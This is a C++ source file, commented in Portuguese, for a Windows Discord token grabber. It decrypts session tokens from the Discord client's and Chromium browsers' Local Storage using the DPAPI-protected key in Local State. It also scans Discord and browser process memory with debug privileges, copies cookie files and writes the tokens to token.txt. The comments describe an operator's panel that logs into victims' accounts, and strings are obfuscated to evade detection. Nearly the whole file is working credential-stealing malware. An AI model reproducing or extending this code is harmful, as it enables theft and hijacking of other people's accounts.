// language: C++, file: discord.cpp, target: Windows 10/11, GCC/MSVC
//
// O cliente Discord guarda o token no Local Storage (LevelDB). Em versoes
// novas o valor vem CIFRADO, com o prefixo "dQw4w9WgXcQ:", e a chave e a mesma
// do Chromium: Local State -> os_crypt.encrypted_key -> DPAPI -> AES-256.
// Sem decifrar isso o grabber entregava um blob e o operador nao entrava em
// conta nenhuma. Aqui o token sai pronto para uso.

#include "discord.h"
#include "crypto.h"
#include "file_utils.h"

#include <leveldb/db.h>
#include <leveldb/iterator.h>

#include <tlhelp32.h>

#include <cstring>
#include <set>
#include <string>
#include <vector>

namespace {

constexpr char kEncryptedPrefix[] = "dQw4w9WgXcQ:";
constexpr size_t kNonceSize = 12;
constexpr size_t kTagSize = 16;

std::string decode_local_storage_value(const std::string& raw) {
    if (raw.empty()) return {};

    const unsigned char marker = static_cast<unsigned char>(raw[0]);
    if (marker == 1) return raw.substr(1);
    if (marker != 0 || raw.size() < 3) return {};

    std::wstring utf16;
    utf16.reserve(raw.size() / 2);
    for (size_t i = 1; i + 1 < raw.size(); i += 2) {
        utf16.push_back(static_cast<wchar_t>(
            static_cast<unsigned char>(raw[i]) |
            (static_cast<unsigned char>(raw[i + 1]) << 8)));
    }
    return narrow_utf8(utf16);
}

bool is_discord_token_key(const std::string& key) {
    if (key.find(XOBF("discord.com")) == std::string::npos) return false;
    const size_t separator = key.rfind('\0');
    if (separator == std::string::npos || separator + 1 >= key.size()) {
        return false;
    }

    std::string suffix = key.substr(separator + 1);
    if (!suffix.empty() && static_cast<unsigned char>(suffix[0]) == 1) {
        suffix.erase(suffix.begin());
    }
    return suffix == XOBF("token");
}

std::string unquote_json_string(const std::string& value) {
    if (value.size() < 2 || value.front() != '"' || value.back() != '"') {
        return value;
    }

    std::string result;
    result.reserve(value.size() - 2);
    for (size_t i = 1; i + 1 < value.size(); ++i) {
        if (value[i] != '\\') {
            result.push_back(value[i]);
            continue;
        }
        if (i + 2 >= value.size()) break;
        const char escaped = value[++i];
        switch (escaped) {
            case '"': result.push_back('"'); break;
            case '\\': result.push_back('\\'); break;
            case '/': result.push_back('/'); break;
            case 'b': result.push_back('\b'); break;
            case 'f': result.push_back('\f'); break;
            case 'n': result.push_back('\n'); break;
            case 'r': result.push_back('\r'); break;
            case 't': result.push_back('\t'); break;
            default: result.push_back(escaped); break;
        }
    }
    return result;
}

std::vector<BYTE> b64url_decode(const std::string& text) {
    std::string fixed = text;
    for (char& ch : fixed) {
        if (ch == '-') {
            ch = '+';
        } else if (ch == '_') {
            ch = '/';
        }
    }
    while (fixed.size() % 4 != 0) fixed.push_back('=');
    return b64_decode(fixed);
}

bool is_token_char(char ch) {
    const unsigned char byte = static_cast<unsigned char>(ch);
    return (byte >= 'A' && byte <= 'Z') || (byte >= 'a' && byte <= 'z') ||
           (byte >= '0' && byte <= '9') || byte == '.' || byte == '_' ||
           byte == '-';
}

// O primeiro segmento de um token do Discord e base64 do id do usuario: tem que
// decodificar para 17-20 digitos. E essa checagem que separa token de qualquer
// texto com pontos — sem ela, qualquer blob base64 virava XOBF("token").
bool first_segment_is_user_id(const std::string& segment) {
    if (segment.size() < 22 || segment.size() > 30) return false;
    const std::vector<BYTE> raw = b64url_decode(segment);
    if (raw.size() < 16 || raw.size() > 21) return false;
    for (const BYTE byte : raw) {
        if (byte < '0' || byte > '9') return false;
    }
    return true;
}

bool valid_user_token(const std::string& token) {
    if (token.size() < 45 || token.size() > 140) return false;
    for (const unsigned char ch : token) {
        if (ch == '.') continue;
        const bool base64url = (ch >= 'A' && ch <= 'Z') ||
                               (ch >= 'a' && ch <= 'z') ||
                               (ch >= '0' && ch <= '9') || ch == '_' ||
                               ch == '-';
        if (!base64url) return false;
    }
    // formato legado: "mfa." + bloco unico
    if (token.rfind("mfa.", 0) == 0) return token.size() >= 80;

    const size_t first = token.find('.');
    if (first == std::string::npos) return false;
    const size_t second = token.find('.', first + 1);
    if (second == std::string::npos) return false;
    if (token.find('.', second + 1) != std::string::npos) return false;
    const size_t middle = second - first - 1;
    const size_t tail = token.size() - second - 1;
    if (middle < 5 || middle > 10) return false;
    if (tail < 26 || tail > 44) return false;
    return first_segment_is_user_id(token.substr(0, first));
}

std::string json_string_value(const std::string& json, const std::string& key) {
    const std::string needle = "\"" + key + "\"";
    size_t at = json.find(needle);
    if (at == std::string::npos) return {};
    at = json.find(':', at + needle.size());
    if (at == std::string::npos) return {};
    at = json.find('"', at);
    if (at == std::string::npos) return {};
    const size_t end = json.find('"', at + 1);
    if (end == std::string::npos) return {};
    return json.substr(at + 1, end - at - 1);
}

// Chave mestra: Local State -> os_crypt.encrypted_key, base64, prefixo "DPAPI"
// de 5 bytes e depois o blob que o DPAPI devolve em texto.
std::vector<BYTE> local_state_key(const std::wstring& local_state_path) {
    std::vector<BYTE> bytes;
    if (!read_all_bytes(local_state_path, bytes) || bytes.empty()) return {};

    const std::string json(bytes.begin(), bytes.end());
    const std::string encoded = json_string_value(json, "encrypted_key");
    if (encoded.empty()) return {};

    std::vector<BYTE> wrapped = b64_decode(encoded);
    if (wrapped.size() <= 5 || std::memcmp(wrapped.data(), "DPAPI", 5) != 0) {
        return {};
    }
    const std::vector<BYTE> protect_input(wrapped.begin() + 5, wrapped.end());
    std::vector<BYTE> key;
    return dpapi_decrypt(protect_input, key) ? key : std::vector<BYTE>();
}

bool gcm_open(const std::vector<BYTE>& blob, const std::vector<BYTE>& key,
              std::string& plain) {
    plain.clear();
    if (key.empty() || blob.size() < kNonceSize + kTagSize + 1) return false;
    const std::vector<BYTE> nonce(blob.begin(), blob.begin() + kNonceSize);
    const std::vector<BYTE> tag(blob.end() - kTagSize, blob.end());
    const std::vector<BYTE> ciphertext(blob.begin() + kNonceSize,
                                       blob.end() - kTagSize);
    std::vector<BYTE> out;
    if (!aes_gcm_decrypt(key, nonce, ciphertext, tag, out)) return false;
    plain.assign(out.begin(), out.end());
    return true;
}

bool decrypt_value(const std::string& value, const std::vector<BYTE>& key,
                   std::string& plain) {
    plain.clear();

    // 1) cliente desktop atual: "dQw4w9WgXcQ:" + base64(nonce|ct|tag)
    if (value.rfind(kEncryptedPrefix, 0) == 0) {
        const std::vector<BYTE> blob =
            b64_decode(value.substr(std::strlen(kEncryptedPrefix)));
        return gcm_open(blob, key, plain);
    }

    // 2) esquema Chromium v10/v11, caso o cliente use o mesmo envelope
    if (value.size() > 3 && value[0] == 'v' && value[1] == '1' &&
        (value[2] == '0' || value[2] == '1')) {
        const std::vector<BYTE> blob(value.begin() + 3, value.end());
        return gcm_open(blob, key, plain);
    }

    // 3) blob DPAPI cru
    {
        std::vector<BYTE> decrypted;
        const std::vector<BYTE> raw(value.begin(), value.end());
        if (raw.size() > 20 && dpapi_decrypt(raw, decrypted) &&
            !decrypted.empty()) {
            plain.assign(decrypted.begin(), decrypted.end());
            return true;
        }
    }

    // 4) texto puro (clientes antigos)
    plain = value;
    return true;
}

size_t collect_tokens(const std::wstring& leveldb_path,
                      const std::wstring& local_state_path,
                      std::set<std::string>& tokens) {
    const std::vector<BYTE> key = local_state_key(local_state_path);

    leveldb::Options options;
    options.create_if_missing = false;
    options.paranoid_checks = false;
    options.max_open_files = 64;

    const std::string database_path = narrow_utf8(leveldb_path);
    leveldb::DB* raw_db = nullptr;
    leveldb::Status status = leveldb::DB::Open(options, database_path, &raw_db);
    if (!status.ok()) {
        leveldb::RepairDB(database_path, options);
        status = leveldb::DB::Open(options, database_path, &raw_db);
    }
    if (!status.ok() || !raw_db) {
        delete raw_db;
        return 0;
    }

    size_t added = 0;
    leveldb::Iterator* iterator = raw_db->NewIterator(leveldb::ReadOptions());
    for (iterator->SeekToFirst(); iterator->Valid(); iterator->Next()) {
        if (!iterator->status().ok()) break;

        const std::string raw_key = iterator->key().ToString();
        if (!is_discord_token_key(raw_key)) continue;

        const std::string value =
            decode_local_storage_value(iterator->value().ToString());
        const std::string quoted = unquote_json_string(value);

        std::string token;
        if (!decrypt_value(quoted, key, token)) continue;
        if (!valid_user_token(token)) continue;
        if (tokens.insert(token).second) ++added;
    }

    delete iterator;
    delete raw_db;
    return added;
}

// Copia um perfil para temporario (o cliente mantem LOCK no LevelDB rodando) e
// apaga a copia depois.
size_t collect_from_profile(const std::wstring& leveldb_source,
                            const std::wstring& local_state_source,
                            const std::wstring& scratch_root,
                            size_t index, std::set<std::string>& tokens) {
    if (!directory_exists(leveldb_source)) return 0;
    const std::wstring scratch =
        join_path(scratch_root, L"profile_" + std::to_wstring(index));
    ensure_directory(scratch);
    const std::wstring leveldb_copy = join_path(scratch, L"leveldb");
    if (!copy_directory(leveldb_source, leveldb_copy)) {
        delete_tree(scratch);
        return 0;
    }
    const std::wstring local_state_copy = join_path(scratch, XOBFW(L"Local State"));
    copy_file_if_exists(local_state_source, local_state_copy);

    const size_t added = collect_tokens(leveldb_copy, local_state_copy, tokens);
    delete_tree(scratch);
    return added;
}

// ---------------------------------------------------------------- memoria
// O LevelDB guarda o token que o cliente escreveu por ultimo — que pode ser de
// sessao ja encerrada. A sessao VIVA esta na memoria dos processos do Discord.
// Ler dali e o que faz o botao funcionar quando o disco esta velho.

void evaluate_run(const std::string& run, std::set<std::string>& out) {
    if (run.size() < 45) return;
    if (valid_user_token(run)) out.insert(run);
    std::vector<std::string> parts;
    std::string current;
    for (const char ch : run) {
        if (ch == '.') {
            parts.push_back(current);
            current.clear();
        } else {
            current.push_back(ch);
        }
    }
    parts.push_back(current);
    for (size_t i = 0; i + 2 < parts.size(); ++i) {
        const std::string candidate =
            parts[i] + "." + parts[i + 1] + "." + parts[i + 2];
        if (valid_user_token(candidate)) out.insert(candidate);
    }
}

void harvest(const char* data, size_t size, bool wide,
             std::set<std::string>& out) {
    std::string run;
    run.reserve(160);
    for (size_t i = 0; i < size; ++i) {
        char ch = data[i];
        if (wide) {
            if (i + 1 >= size) break;
            if (data[i + 1] != 0) {
                ++i;
                if (run.size() >= 45) evaluate_run(run, out);
                run.clear();
                continue;
            }
            ++i;
        }
        if (is_token_char(ch)) {
            run.push_back(ch);
            if (run.size() > 400) run.clear();
        } else if (!run.empty()) {
            if (run.size() >= 45) evaluate_run(run, out);
            run.clear();
        }
    }
    if (run.size() >= 45) evaluate_run(run, out);
}

bool enable_debug_privilege() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(),
                          TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token)) {
        return false;
    }
    LUID luid = {};
    bool ok = false;
    if (LookupPrivilegeValueW(nullptr, L"SeDebugPrivilege", &luid)) {
        TOKEN_PRIVILEGES privileges = {};
        privileges.PrivilegeCount = 1;
        privileges.Privileges[0].Luid = luid;
        privileges.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ok = AdjustTokenPrivileges(token, FALSE, &privileges, 0, nullptr,
                                   nullptr) != 0;
    }
    CloseHandle(token);
    return ok;
}

discord_memory_stats& scan_stats() {
    static discord_memory_stats stats = {};
    return stats;
}

void scan_handle(HANDLE process, std::set<std::string>& out,
                 size_t budget_bytes, size_t& used) {
    MEMORY_BASIC_INFORMATION info = {};
    unsigned char* address = nullptr;
    const size_t chunk = 1 << 20;
    std::vector<unsigned char> buffer(chunk + 512);
    // diagnostico opcional: D2P_SCAN_DEBUG=1
    const bool debug = GetEnvironmentVariableW(L"D2P_SCAN_DEBUG", nullptr, 0) > 0;
    int visited = 0;

    while (used < budget_bytes) {
        if (VirtualQueryEx(process, address, &info, sizeof(info)) !=
            sizeof(info)) {
            if (debug) std::printf("[scan] fim na consulta em %p\n", address);
            break;
        }
        unsigned char* base = static_cast<unsigned char*>(info.BaseAddress);
        const size_t region = static_cast<size_t>(info.RegionSize);
        if (region == 0) break;
        const unsigned char* next = base + region;
        if (next <= address) {
            if (debug) std::printf("[scan] parada de sanidade em %p size=%zu\n", base, region);
            break;
        }
        address = const_cast<unsigned char*>(next);
        if (debug && visited++ < 12) {
            std::printf("[scan] %p size=%.1f MB type=%lu prot=0x%lx state=%lu\n",
                        base, region / 1048576.0, info.Type, info.Protect,
                        info.State);
        }

        const DWORD protect = info.Protect & 0xFF;
        ++scan_stats().regions_total;
        const bool readable =
            info.State == MEM_COMMIT && (info.Protect & PAGE_GUARD) == 0 &&
            (info.Protect & PAGE_NOACCESS) == 0 &&
            (protect == PAGE_READONLY || protect == PAGE_READWRITE ||
             protect == PAGE_WRITECOPY || protect == PAGE_EXECUTE_READ ||
             protect == PAGE_EXECUTE_READWRITE ||
             protect == PAGE_EXECUTE_WRITECOPY);
        if (!readable) {
            ++scan_stats().regions_skipped_protect;
            continue;
        }
        // so heap privado: V8 e CRT alocam por VirtualAlloc. Memoria mapeada de
        // arquivo/dispositivo (GPU, shared memory) e gigante e nunca tem token.
        if (info.Type != MEM_PRIVATE) {
            ++scan_stats().regions_skipped_type;
            continue;
        }

        for (size_t offset = 0; offset < region && used < budget_bytes;) {
            size_t want = region - offset;
            if (want > chunk) want = chunk;
            SIZE_T got = 0;
            if (!ReadProcessMemory(process, base + offset, buffer.data(), want,
                                   &got) ||
                got == 0) {
                ++scan_stats().regions_failed;
                break;
            }
            harvest(reinterpret_cast<const char*>(buffer.data()),
                    static_cast<size_t>(got), false, out);
            // UTF-16 so quando o bloco tem cara de UTF-16 (muitos zeros):
            // varrer todo bloco duas vezes de graca custa 3x o tempo
            size_t zero_bytes = 0;
            const size_t sample = static_cast<size_t>(got) < 4096
                                      ? static_cast<size_t>(got)
                                      : 4096;
            for (size_t i = 0; i < sample; ++i) {
                if (buffer[i] == 0) ++zero_bytes;
            }
            if (zero_bytes * 4 > sample) {
                harvest(reinterpret_cast<const char*>(buffer.data()),
                        static_cast<size_t>(got), true, out);
                if (got > 1) {
                    harvest(reinterpret_cast<const char*>(buffer.data()) + 1,
                            static_cast<size_t>(got) - 1, true, out);
                }
            }
            used += got;
            scan_stats().bytes_read += got;
            // avanca SEMPRE. O overlap de 64 bytes e para token cortado na
            // borda do chunk; sem o piso de progresso, uma leitura de 64 bytes
            // travava o laco lendo o mesmo pedaco para sempre.
            if (static_cast<size_t>(got) > 64) {
                offset += static_cast<size_t>(got) - 64;
            } else {
                offset += static_cast<size_t>(got);
            }
        }
    }
}

void scan_processes(const wchar_t* const* names, size_t name_count,
                    std::set<std::string>& out, size_t budget_bytes,
                    size_t& used) {
    const size_t per_process_cap = 320 * 1024 * 1024;
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W entry = {};
    entry.dwSize = sizeof(entry);
    if (Process32FirstW(snapshot, &entry)) {
        do {
            bool match = false;
            for (size_t i = 0; i < name_count && !match; ++i) {
                if (_wcsicmp(entry.szExeFile, names[i]) == 0) match = true;
            }
            if (!match) continue;
            ++scan_stats().processes_seen;
            HANDLE process = OpenProcess(
                PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_VM_READ, FALSE,
                entry.th32ProcessID);
            if (!process) {
                process = OpenProcess(PROCESS_VM_READ, FALSE,
                                      entry.th32ProcessID);
            }
            if (!process) {
                ++scan_stats().processes_denied;
                continue;
            }
            ++scan_stats().processes_opened;
            // teto POR PROCESSO: sem isso o primeiro processo grande come o
            // orcamento inteiro e o renderer — onde o token costuma estar —
            // nunca e lido
            size_t local_used = 0;
            size_t cap = per_process_cap;
            if (cap > budget_bytes - used) cap = budget_bytes - used;
            scan_handle(process, out, cap, local_used);
            used += local_used;
            CloseHandle(process);
            if (out.size() >= 4) break;
        } while (Process32NextW(snapshot, &entry) && used < budget_bytes);
    }
    CloseHandle(snapshot);
}

}  // namespace

discord_memory_stats last_discord_memory_stats() { return scan_stats(); }

// Diagnostico: roda o mesmo extrator numa memoria qualquer e devolve quantos
// tokens validos achou. Usado pelo auto-teste da sonda.
size_t discord_debug_harvest(const char* data, size_t size) {
    std::set<std::string> tokens;
    harvest(data, size, false, tokens);
    const size_t ascii = tokens.size();
    harvest(data, size, true, tokens);
    return ascii * 1000 + (tokens.size() - ascii);
}

size_t discord_debug_validate(const std::string& token) {
    return valid_user_token(token) ? 1 : 0;
}

std::vector<std::string> extract_discord_tokens_mem(
    const std::wstring& leveldb_path, const std::wstring& local_state_path) {
    std::set<std::string> tokens;
    collect_tokens(leveldb_path, local_state_path, tokens);
    return std::vector<std::string>(tokens.begin(), tokens.end());
}

size_t extract_discord_tokens(const std::wstring& leveldb_path,
                              const std::wstring& local_state_path,
                              const std::wstring& token_file) {
    const std::vector<std::string> tokens =
        extract_discord_tokens_mem(leveldb_path, local_state_path);
    if (tokens.empty()) return 0;

    std::string output;
    for (const std::string& token : tokens) {
        output += token;
        output += "\r\n";
    }
    return write_utf8_file(token_file, output) ? tokens.size() : 0;
}

std::vector<std::string> read_discord_memory_tokens(size_t budget_mb) {
    std::set<std::string> tokens;
    scan_stats() = discord_memory_stats();
    const size_t budget = (budget_mb ? budget_mb : 1200) * 1024 * 1024;
    enable_debug_privilege();

    // 1) cliente desktop: aqui vive a sessao viva
    const wchar_t* desktop[] = {XOBFW(L"Discord.exe"), XOBFW(L"DiscordPTB.exe"),
                                XOBFW(L"DiscordCanary.exe")};
    size_t used = 0;
    scan_processes(desktop, std::size(desktop), tokens, budget, used);

    // 2) se o desktop nao deu token, tenta o Discord web nos navegadores
    if (tokens.empty()) {
        const wchar_t* browsers[] = {L"chrome.exe", L"msedge.exe",
                                     L"brave.exe", L"vivaldi.exe",
                                     L"opera.exe"};
        size_t browser_used = 0;
        scan_processes(browsers, std::size(browsers), tokens,
                       budget / 2, browser_used);
    }
    return std::vector<std::string>(tokens.begin(), tokens.end());
}

std::vector<std::string> read_process_memory_tokens(unsigned long pid,
                                                   size_t budget_mb) {
    std::set<std::string> tokens;
    scan_stats() = discord_memory_stats();
    HANDLE process = OpenProcess(
        PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_VM_READ, FALSE,
        static_cast<DWORD>(pid));
    if (!process) return {};
    ++scan_stats().processes_seen;
    ++scan_stats().processes_opened;
    size_t used = 0;
    scan_handle(process, tokens, (budget_mb ? budget_mb : 1200) * 1024 * 1024,
                used);
    CloseHandle(process);
    return std::vector<std::string>(tokens.begin(), tokens.end());
}

std::vector<std::string> read_discord_tokens() {
    // ordem importa: memoria (sessao viva) primeiro, disco depois. O painel
    // tenta na ordem e abre a conta com o primeiro que o Discord aceitar.
    std::vector<std::string> ordered;
    std::set<std::string> seen;
    auto keep = [&](const std::string& token) {
        if (token.empty()) return;
        if (seen.insert(token).second) ordered.push_back(token);
    };

    for (const std::string& token : read_discord_memory_tokens(0)) {
        keep(token);
    }

    wchar_t temp_root[MAX_PATH] = {};
    if (GetTempPathW(static_cast<DWORD>(std::size(temp_root)), temp_root) == 0) {
        return ordered;
    }
    const std::wstring scratch_root =
        join_path(std::wstring(temp_root),
                  XOBFW(L"2p_discord_")+ std::to_wstring(GetCurrentProcessId()));
    ensure_directory(scratch_root);
    std::set<std::string> disk;


    size_t index = 0;
    const std::wstring roaming = get_known_folder(CSIDL_APPDATA);
    const wchar_t* clients[] = {XOBFW(L"discord"), XOBFW(L"discordptb"), XOBFW(L"discordcanary")};
    if (!roaming.empty()) {
        for (const wchar_t* client : clients) {
            const std::wstring base = join_path(roaming, client);
            if (!directory_exists(base)) continue;
            collect_from_profile(join_path(base, L"Local Storage\\leveldb"),
                                 join_path(base, XOBFW(L"Local State")), scratch_root,
                                 index++, disk);
        }
    }

    // Navegadores Chromium: o Discord web guarda o mesmo token no Local Storage.
    const std::wstring local = get_known_folder(CSIDL_LOCAL_APPDATA);
    if (!local.empty()) {
        struct browser_root {
            const wchar_t* relative;
            const wchar_t* local_state;
        };
        const browser_root browsers[] = {
            {XOBFW(L"Google\\Chrome\\User Data"), XOBFW(L"Local State")},
            {XOBFW(L"Microsoft\\Edge\\User Data"), XOBFW(L"Local State")},
            {XOBFW(L"BraveSoftware\\Brave-Browser\\User Data"), XOBFW(L"Local State")},
            {XOBFW(L"Vivaldi\\User Data"), XOBFW(L"Local State")},
        };
        const wchar_t* profiles[] = {L"Default", L"Profile 1", L"Profile 2",
                                     L"Profile 3"};
        for (const browser_root& browser : browsers) {
            const std::wstring root = join_path(local, browser.relative);
            if (!directory_exists(root)) continue;
            const std::wstring local_state =
                join_path(root, browser.local_state);
            for (const wchar_t* profile : profiles) {
                collect_from_profile(
                    join_path(join_path(root, profile),
                              L"Local Storage\\leveldb"),
                    local_state, scratch_root, index++, disk);
            }
        }
    }

    // disco depois: cobre conta que a memoria nao tem (cliente fechado, outro
    // perfil). Token de sessao encerrada entra aqui e o painel descarta.
    for (const std::string& token : disk) {
        keep(token);
    }

    delete_tree(scratch_root);
    return ordered;
}

size_t grab_discord(const std::wstring& out_dir) {
    const std::wstring roaming = get_known_folder(CSIDL_APPDATA);
    if (roaming.empty()) return 0;

    const std::wstring source = join_path(roaming, XOBFW(L"discord"));
    if (!directory_exists(source)) return 0;

    const std::wstring destination = join_path(out_dir, XOBFW(L"discord"));
    if (!ensure_directory(destination)) return 0;

    copy_file_if_exists(join_path(source, XOBFW(L"Local State")),
                        join_path(destination, XOBFW(L"Local State")));
    copy_file_if_exists(
        join_path(source, XOBFW(L"Network\\Cookies")),
        join_path(destination, XOBFW(L"Network\\Cookies")));
    copy_file_if_exists(
        join_path(source, XOBFW(L"Network\\Cookies-journal")),
        join_path(destination, XOBFW(L"Network\\Cookies-journal")));

    const std::wstring copied_leveldb =
        join_path(destination, L"leveldb");
    copy_directory(join_path(source, L"Local Storage\\leveldb"),
                   copied_leveldb);

    // token.txt: sessao viva (memoria) primeiro, disco depois. Na coleta o
    // cliente costuma estar aberto — e ali esta o token que ainda vale.
    std::set<std::string> merged;
    for (const std::string& token : read_discord_memory_tokens(0)) {
        merged.insert(token);
    }
    for (const std::string& token : extract_discord_tokens_mem(
             copied_leveldb, join_path(destination, XOBFW(L"Local State")))) {
        merged.insert(token);
    }
    if (merged.empty()) return 0;
    std::string output;
    for (const std::string& token : merged) {
        output += token;
        output += "\r\n";
    }
    return write_utf8_file(join_path(destination, XOBFW(L"token.txt")), output)
               ? merged.size()
               : 0;
}
